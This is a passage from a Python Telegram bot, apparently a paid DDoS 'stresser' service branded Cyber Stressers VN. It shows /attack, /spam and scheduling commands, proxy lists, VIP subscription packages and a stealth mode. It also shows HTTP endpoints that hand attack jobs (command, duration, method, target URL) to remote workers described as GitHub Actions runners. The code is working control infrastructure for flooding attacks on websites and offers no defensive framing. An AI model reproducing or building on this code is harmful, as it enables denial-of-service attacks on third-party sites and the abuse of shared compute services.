            return await update.message.reply_text(f"⚠️ <b>Lỗi cú pháp:</b> {help_text}", parse_mode='HTML')
        if extra_args: await func(update, context, *extra_args)
        else: await func(update, context)
    return wrapper


def _worker_auth_ok(request):
    return request.headers.get('X-Worker-Token', '') == _worker_token()


def _upsert_worker(data):
    worker_id = str(data.get('worker_id') or '').strip()[:80]
    if not worker_id:
        return None
    try:
        max_slots = max(1, min(10, int(data.get('max_slots', 1) or 1)))
    except (TypeError, ValueError):
        max_slots = 1
    tags = data.get('tags') or []
    if isinstance(tags, str):
        tags = [t.strip() for t in tags.split(',') if t.strip()]
    tags = [str(t)[:30] for t in tags][:10]
    old = worker_registry.get(worker_id, {})
    worker = {
        'worker_id': worker_id,
        'hostname': str(data.get('hostname') or '')[:100],
        'max_slots': max_slots,
        'tags': tags,
        'version': str(data.get('version') or '')[:30],
        'last_seen': time.time(),
        'registered_at': old.get('registered_at', time.time()),
        'running': old.get('running', 0),
    }
    worker_registry[worker_id] = worker
    return worker


async def worker_register_handler(request):
    if not _worker_auth_ok(request):
        return web.json_response({'ok': False, 'error': 'unauthorized'}, status=401)
    try:
        data = await request.json()
    except Exception:
        return web.json_response({'ok': False, 'error': 'bad json'}, status=400)
    worker = _upsert_worker(data)
    if not worker:
        return web.json_response({'ok': False, 'error': 'missing worker_id'}, status=400)
    return web.json_response({
        'ok': True,
        'worker_id': worker['worker_id'],
        'worker_mode': get_system_setting('worker_mode', 'auto'),
    })


async def worker_heartbeat_handler(request):
    if not _worker_auth_ok(request):
        return web.json_response({'ok': False, 'error': 'unauthorized'}, status=401)
    try:
        data = await request.json()
    except Exception:
        return web.json_response({'ok': False, 'error': 'bad json'}, status=400)
    worker_id = str(data.get('worker_id') or '')
    worker = worker_registry.get(worker_id)
    if not worker:
        worker = _upsert_worker(data)
        if not worker:
            return web.json_response({'ok': False, 'need_register': True})
    worker['last_seen'] = time.time()
    cancel_ids = [
        jid for jid, job in remote_running_jobs.items()
        if job.get('worker_id') == worker_id and job.get('cancelled')
    ]
    return web.json_response({
        'ok': True,
        'cancel_job_ids': cancel_ids,
        'worker_mode': get_system_setting('worker_mode', 'auto'),
    })


async def worker_pull_handler(request):
    if not _worker_auth_ok(request):
        return web.json_response({'ok': False, 'error': 'unauthorized'}, status=401)
    try:
        data = await request.json()
    except Exception:
        return web.json_response({'ok': False, 'error': 'bad json'}, status=400)
    worker_id = str(data.get('worker_id') or '')
    worker = worker_registry.get(worker_id)
    if not worker:
        return web.json_response({'ok': False, 'need_register': True})
    now = time.time()
    worker['last_seen'] = now
    if worker.get('running', 0) >= worker.get('max_slots', 1):
        return web.json_response({'ok': True, 'job': None})

    job = None
    for candidate in sorted(remote_pending_jobs.values(), key=lambda j: j['created_at']):
        if _worker_matches_job(worker, candidate):
            job = candidate
            break
    if not job:
        return web.json_response({'ok': True, 'job': None})

    remote_pending_jobs.pop(job['job_id'], None)
    job['worker_id'] = worker_id
    job['started_at'] = now
    remote_running_jobs[job['job_id']] = job
    worker['running'] = worker.get('running', 0) + 1
    logger.info(f"[WORKER] job={job['job_id']} -> {worker_id}")
    return web.json_response({
        'ok': True,
        'job': {
            'job_id': job['job_id'],
            'command': job['command'],
            'attack_time': job['attack_time'],
            'method_name': job['method_name'],
            'url': job['url'],
        }
    })


async def worker_report_handler(request):
    if not _worker_auth_ok(request):
        return web.json_response({'ok': False, 'error': 'unauthorized'}, status=401)
    try:
        data = await request.json()
    except Exception:
        return web.json_response({'ok': False, 'error': 'bad json'}, status=400)
    worker_id = str(data.get('worker_id') or '')
    job_id = str(data.get('job_id') or '')
    job = remote_running_jobs.pop(job_id, None)
    if not job or job.get('worker_id') != worker_id:
        return web.json_response({'ok': True, 'ignored': True})

    worker = worker_registry.get(worker_id)
    if worker:
        worker['last_seen'] = time.time()
        worker['running'] = max(0, worker.get('running', 0) - 1)

    status = str(data.get('status') or 'error').lower()
    if status not in ('success', 'error', 'timeout', 'cancelled'):
        status = 'error'
    try:
        elapsed = float(data.get('elapsed') or 0)
    except (TypeError, ValueError):
        elapsed = 0
    await _finish_remote_job(
        job, status,
        stdout=str(data.get('stdout') or '')[:4000],
        stderr=str(data.get('stderr') or '')[:4000],
        elapsed=elapsed,
        exit_code=data.get('exit_code')
    )
    return web.json_response({'ok': True})


async def workers_command(update, context):
    if not is_admin(update.message.from_user.id): return
    is_private = update.message.chat.type == 'private'
    if get_stealth_mode() and not is_private: return

    now = time.time()
    online = 0
    total_slots = 0
    lines = ["🖥 <b>Worker GitHub Actions</b>", ""]
    for worker in sorted(worker_registry.values(), key=lambda w: w['worker_id']):
        alive = _worker_online(worker, now)
        if alive:
            online += 1
            total_slots += worker.get('max_slots', 1)
        lines.append(
            f"{'🟢' if alive else '🔴'} <code>{escape(worker['worker_id'])}</code> — "
            f"{worker.get('running', 0)}/{worker.get('max_slots', 1)} slot · "
            f"{int(now - worker.get('last_seen', now))}s trước"
        )
    if not worker_registry:
        lines.append("<i>Chưa có worker nào đăng ký.</i>")
    lines.extend([
        "",
        f"📶 Online: <b>{online}</b> · Tổng slot: <b>{total_slots}</b>",
        f"⚙️ Mode: <b>{escape(get_system_setting('worker_mode', 'auto'))}</b>",
        f"⏳ Pending: <b>{len(remote_pending_jobs)}</b> · "
        f"Running: <b>{len(remote_running_jobs)}</b>",
        f"🔑 Token: <code>{escape(_worker_token())}</code>",
    ])
    await update.message.reply_text("\n".join(lines), parse_mode='HTML')


async def set_worker_mode_command(update, context):
    if not is_admin(update.message.from_user.id): return
    is_private = update.message.chat.type == 'private'
    if get_stealth_mode() and not is_private: return
    if len(context.args) < 1:
        return await update.message.reply_text(
            "⚙️ <b>Worker mode hiện tại:</b> "
            f"<code>{escape(get_system_setting('worker_mode', 'auto'))}</code>\n\n"
            "<code>/setworkermode [auto|only|off]</code>\n"
            "▸ auto — dùng worker nếu có, không có thì chạy local\n"
            "▸ only — chỉ chạy qua worker\n"
            "▸ off — chỉ chạy local",
            parse_mode='HTML'
        )
    mode = context.args[0].lower()
    if mode not in ('auto', 'only', 'off'):
        return await update.message.reply_text("⚠️ <b>Chỉ dùng: auto / only / off</b>", parse_mode='HTML')
    db_query('REPLACE INTO settings (key, value) VALUES ("worker_mode", ?)', (mode,))
    await update.message.reply_text(f"✅ <b>Worker mode:</b> <code>{mode}</code>", parse_mode='HTML')


async def set_worker_token_command(update, context):
    if not is_admin(update.message.from_user.id): return
    is_private = update.message.chat.type == 'private'
    if get_stealth_mode() and not is_private: return
    if len(context.args) < 1:
        return await update.message.reply_text(
            f"🔑 Token hiện tại: <code>{escape(_worker_token())}</code>\n"
            "Đổi bằng: <code>/setworkertoken [token_mới]</code>",
            parse_mode='HTML'
        )
    token = context.args[0].strip()
    if len(token) < 8:
        return await update.message.reply_text("⚠️ <b>Token quá ngắn (tối thiểu 8 ký tự)!</b>", parse_mode='HTML')
    db_query('REPLACE INTO settings (key, value) VALUES ("worker_token", ?)', (token,))
    await update.message.reply_text("✅ <b>Đã đổi worker token.</b>", parse_mode='HTML')


async def health_handler(request):
    return web.json_response({
        'status': 'ok',
        'uptime': int(time.time() - START_TIME),
        'uptime_human': str(timedelta(seconds=int(time.time() - START_TIME))),
        'active_tasks': get_global_running_count(),
        'queued': len(attack_queue),
        'global_max': get_global_max_concurrent(),
        'scheduled': len(scheduled_tasks),
        'looping': len(looping_tasks),
        'cache_vip': len(_vip_cache)
    })


async def start_health_server():
    try:
        app = web.Application()
        app.router.add_get('/health', health_handler)
        app.router.add_post('/worker/register', worker_register_handler)
        app.router.add_post('/worker/heartbeat', worker_heartbeat_handler)
        app.router.add_post('/worker/pull', worker_pull_handler)
        app.router.add_post('/worker/report', worker_report_handler)
        runner = web.AppRunner(app)
        await runner.setup()
        site = web.TCPSite(runner, '0.0.0.0', 8080)
        await site.start()
        logger.info("💚 Health: http://0.0.0.0:8080/health")
    except Exception as e:
        logger.warning(f"Health server fail: {e}")


async def post_init(app):
    await load_pending_schedules(app)
    asyncio.create_task(start_health_server())
    asyncio.create_task(_queue_worker())
    asyncio.create_task(vip_reminder_loop(app))
    asyncio.create_task(auto_backup_loop(app))
    asyncio.create_task(_worker_watchdog_loop())


async def logs_command_wrapper(update, context):
    if not is_admin(update.message.from_user.id): return
    is_private = update.message.chat.type == 'private'
    if get_stealth_mode() and not is_private: return
    await logs_paginated(_fake_callback_update(update), context, 1)


async def methods_command_wrapper(update, context):
    if await check_private_block(update): return
    is_private = update.message.chat.type == 'private'
    if get_stealth_mode() and not is_private: return
    await methods_paginated(_fake_callback_update(update), context, 1)


async def cleanup():
    logger.info("🧹 Đang dọn dẹp...")
    try:
        await async_client.aclose()
    except Exception:
        pass
    try:
        if _db_conn:
            _db_conn.close()
    except Exception:
        pass
    logger.info("✅ Đã dọn dẹp xong!")


def signal_handler(sig, frame):
    logger.info(f"Nhận signal {sig}, đang thoát...")
    sys.exit(0)


signal.signal(signal.SIGINT, signal_handler)
signal.signal(signal.SIGTERM, signal_handler)


def main():
    init_db()
    app = ApplicationBuilder().token(TOKEN).post_init(post_init).build()

    app.add_handler(CommandHandler("start", help_group))
    app.add_handler(CommandHandler("help", help_group))
    app.add_handler(CommandHandler("menu", help_group))
    app.add_handler(CommandHandler("me", thong_tin_vip))
    app.add_handler(CommandHandler("price", xem_gia_vip))
    app.add_handler(CommandHandler("check", check_website))
    app.add_handler(CommandHandler("methods", methods_command_wrapper))
    app.add_handler(CommandHandler("top", leaderboard))
    app.add_handler(CommandHandler("ticket", create_ticket))
    app.add_handler(CommandHandler("history", history_command))
    app.add_handler(CommandHandler("mystats", personal_stats_command))
    app.add_handler(CommandHandler("quota", quota_command))
    app.add_handler(CommandHandler("tasks", tasks_command))
    app.add_handler(CommandHandler("queue", tasks_command))
    app.add_handler(CommandHandler("status", status_command))
    app.add_handler(CommandHandler("referral", referral_command))
    app.add_handler(CommandHandler("invite", referral_command))

    app.add_handler(CommandHandler("attack", tao_choi))
    app.add_handler(CommandHandler("spam", bat_spam))
    app.add_handler(CommandHandler("stopspam", tat_spam))
    app.add_handler(CommandHandler("stop", stop_command))
    app.add_handler(CommandHandler("schedule", dat_lich))
    app.add_handler(CommandHandler("delschedule", huy_lich))
    app.add_handler(CommandHandler("pause", pause_task))
    app.add_handler(CommandHandler("resume", resume_task))

    app.add_handler(CallbackQueryHandler(
        menu_dispatcher,
        pattern="^(menu:|cmd:|methods:page:|logs:page:|history:page:|noop|task:|vip:)"
    ))
    app.add_handler(CallbackQueryHandler(stop_process, pattern="^pkill$"))

    app.add_handler(CommandHandler("botro", toggle_botro))
    app.add_handler(CommandHandler("pkill", stop_process))
    app.add_handler(CommandHandler("on", bot_on))
    app.add_handler(CommandHandler("off", bot_off))
    app.add_handler(CommandHandler("vps", vps_stats))
    app.add_handler(CommandHandler("sysstats", sys_stats))
    app.add_handler(CommandHandler("proxies", danh_sach_proxy))
    app.add_handler(CommandHandler("dlproxies", tai_file_proxy))
    app.add_handler(CommandHandler("setsystem", quan_ly_he_thong_com))
    app.add_handler(CommandHandler("exportlogs", export_logs))
    app.add_handler(CommandHandler("setbackup", set_backup_command))
    app.add_handler(CommandHandler("backups", backup_list_command))
    app.add_handler(CommandHandler("setreferral", set_referral_command))
    app.add_handler(CommandHandler("ban", ban_user))
    app.add_handler(CommandHandler("unban", unban_user))
    app.add_handler(CommandHandler("banlist", ban_list))
    app.add_handler(CommandHandler("workers", workers_command))
    app.add_handler(CommandHandler("workerstatus", workers_command))
    app.add_handler(CommandHandler("setworkermode", set_worker_mode_command))
    app.add_handler(CommandHandler("setworkertoken", set_worker_token_command))

    app.add_handler(CommandHandler("addadmin", make_handler(quan_ly_admin, 1, "/addadmin [id]", "add")))
    app.add_handler(CommandHandler("deladmin", make_handler(quan_ly_admin, 1, "/deladmin [id]", "remove")))
    app.add_handler(CommandHandler("allowprivate", make_handler(quan_ly_chay_rieng, 1, "/allowprivate [id]", "add")))
    app.add_handler(CommandHandler("delprivate", make_handler(quan_ly_chay_rieng, 1, "/delprivate [id]", "remove")))
    app.add_handler(CommandHandler("logs", logs_command_wrapper))
    app.add_handler(CommandHandler("clearlogs", xoa_lich_su_tan_cong))

    app.add_handler(CommandHandler("setpackage", thiet_lap_goi_vip))
    app.add_handler(CommandHandler("editvip", sua_rieng_vip_user))
    app.add_handler(CommandHandler("backup", chu_dong_backup_db))
    app.add_handler(CommandHandler("upload", upload_db))
    app.add_handler(CommandHandler("replyticket", reply_ticket))
    app.add_handler(MessageHandler(filters.Document.ALL, upload_db))

    app.add_handler(CommandHandler("helpadmin", help_admin))
    app.add_handler(CommandHandler("add", make_handler(them_phuong_thuc, 3, "/add [name] [GET/POST/NONE] [url] ...")))
    app.add_handler(CommandHandler("del", make_handler(xoa_phuong_thuc, 1, "/del [name]")))
    app.add_handler(CommandHandler("editmethod", sua_phuong_thuc))
    app.add_handler(CommandHandler("toggle", bat_tat_phuong_thuc))
    app.add_handler(CommandHandler("enable", make_handler(bat_tat_phuong_thuc, 1, "/enable [name]", 1)))
    app.add_handler(CommandHandler("disable", make_handler(bat_tat_phuong_thuc, 1, "/disable [name]", 0)))
    app.add_handler(CommandHandler("vipuser", make_handler(vipuser_with_expiry, 2, "/vipuser [gói] [id] [ngày]", "add")))
    app.add_handler(CommandHandler("delvip", make_handler(vipuser_with_expiry, 1, "/delvip [id]", "remove")))
    app.add_handler(CommandHandler("addgroup", make_handler(them_nhom, 1, "/addgroup [id]")))
    app.add_handler(CommandHandler("delgroup", make_handler(xoa_nhom, 1, "/delgroup [id]")))
    app.add_handler(CommandHandler("addblacklist", make_handler(quan_ly_blacklist, 1, "/addblacklist [domain]", "add")))
    app.add_handler(CommandHandler("delblacklist", make_handler(quan_ly_blacklist, 1, "/delblacklist [domain]", "remove")))

    logger.info("🚀 Bot Cyber Stressers VN v5.5 started!")
    app.run_polling()


if __name__ == "__main__":
    main()
